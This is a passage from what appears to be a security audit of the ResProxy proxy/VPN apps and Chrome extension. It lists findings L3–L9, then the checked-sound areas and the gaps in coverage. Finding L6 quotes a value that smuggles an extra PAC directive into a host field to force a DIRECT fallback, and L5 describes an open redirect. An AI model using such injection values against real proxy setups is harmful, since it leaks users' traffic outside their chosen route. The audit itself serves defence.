- **L3.** Prefs changes (Block WebRTC leaks, Use the helper) aren't applied while connected (`main.ts:114`, `keys()`
  ignores prefs). `READ`.
- **L4.** No `chrome.proxy.settings.onChange` listener: another extension taking the proxy later leaves status
  CONNECTED. `READ`.
- **L5.** `blocked.html` is web-accessible to `<all_urls>` under a fixed ID: sites can detect ResProxy, and when
  disconnected it redirects to any http(s) URL in the hash. `READ`.
- **L6.** `tunnel.ts:1146-1149`: the PAC directive host isn't validated; a host like `a:1; DIRECT; PROXY b` from a
  backup or the proxy editor yields a DIRECT fallback. `READ`.
- **L7.** Pasted-list parser (`core/providers.ts:17-31`, `PROVEN`): a `%` in a URL-form password throws and aborts
  the whole paste; IPv6 literals and passwords containing `@` are skipped silently; `alice:12345:1.2.3.4:8080` is
  stored as host `alice`. Check the Kotlin and Swift parsers against the same inputs.
- **L8.** The `state` message returns every secret (proxy passwords, API keys, WireGuard configs) to the popup and
  options pages (`main.ts:203-207`). `READ`.
- **L9.** Direct mode: open tunnels and WebSockets survive a gate close or rotation (only the helper closes
  connections), so invariant 3's "drops open ones" doesn't hold there. `READ`.

---

## Checked and found sound (don't re-audit)

- **Go engine:** no path sends traffic or DNS outside the chain or past the gate by design: `Build` refuses missing
  hops and bad order, `route()` refuses while rebuilding, in-flight dials don't survive a rebuild on the old chain,
  rule chains that aren't built or gated are refused. Custom DNS / DoH / DoT go through the chain with certificates
  checked. SOCKS5 parsing has no out-of-bounds or panic path. Listeners bind 127.0.0.1 with constant-time compares.
  Every dial has a deadline. No password or WireGuard key in any error, status or log string traced.
- **Control RPC:** TLS 1.3 only, exact-DER client pins checked on TLS, per request and at dispatch; roles on every
  route; body, header and connection limits; fixed error strings; policy removal fails closed; key in the AES-GCM
  store; 8443 kept from inbound forwarding. `pair-control.py` has no shell injection.
- **Tailnet:** exit-node dials are netstack-only and refuse on a pref mismatch; IPv4-mapped / zoned / odd IP forms
  handled; share listener does WhoIs first with size and time limits; inbound handler forwards only to the TUN
  address or opted-in loopback ports; state store crypto correct.
- **Android:** manifest (nothing sensitive exported, immutable PendingIntents, `allowBackup=false`); full-tunnel
  lifecycle (TUN first, old TUN kept); IPv6 routed in full mode; LAN bypass can't reach a public IP through a local
  name; Keystore AES-GCM, backup PBKDF2 210k + AAD; no secrets in `DiagLog` / `Log`.
- **iOS:** Keychain `AfterFirstUnlockThisDeviceOnly`, not synchronizable; `RP_*` hooks and the diag mirror are
  `#if DEBUG` only; network settings before upstream I/O; `chainBroken` never falls back; rule relay fails closed;
  imports always go through a preview; backup and QR-session crypto correct.
- **Chrome:** PAC values are `JSON.stringify`'d and can't be injected; no `dnsResolve`; message API checks the
  sender and has no external surface; `onAuthRequired` answers only matching proxy challenges with bounded retries;
  helper token is CSPRNG, per connect, constant-time, never in URLs; `store.ts` crypto correct; no `innerHTML`;
  `__proto__` keys don't pollute; source maps only in `--watch`.

## Not covered

- Nothing was exercised on a real phone or with real provider accounts.
- `ios/ResProxyCore/Vpn.swift` (wg-quick parser, Mullvad device handling against invariant 7) beyond
  `importPayload`; the lower half of `ios/App/PushBle.swift`; `ios/Widget/` views; `ios/scripts/build-native.sh`.
- Android UI code beyond the security-relevant screens; `android/app/src/main/jni` (vendored hev).
- The cgo root package of `native/wgbridge` was read, not built or tested on this host.
- `scripts/release.sh` and the commit hook.
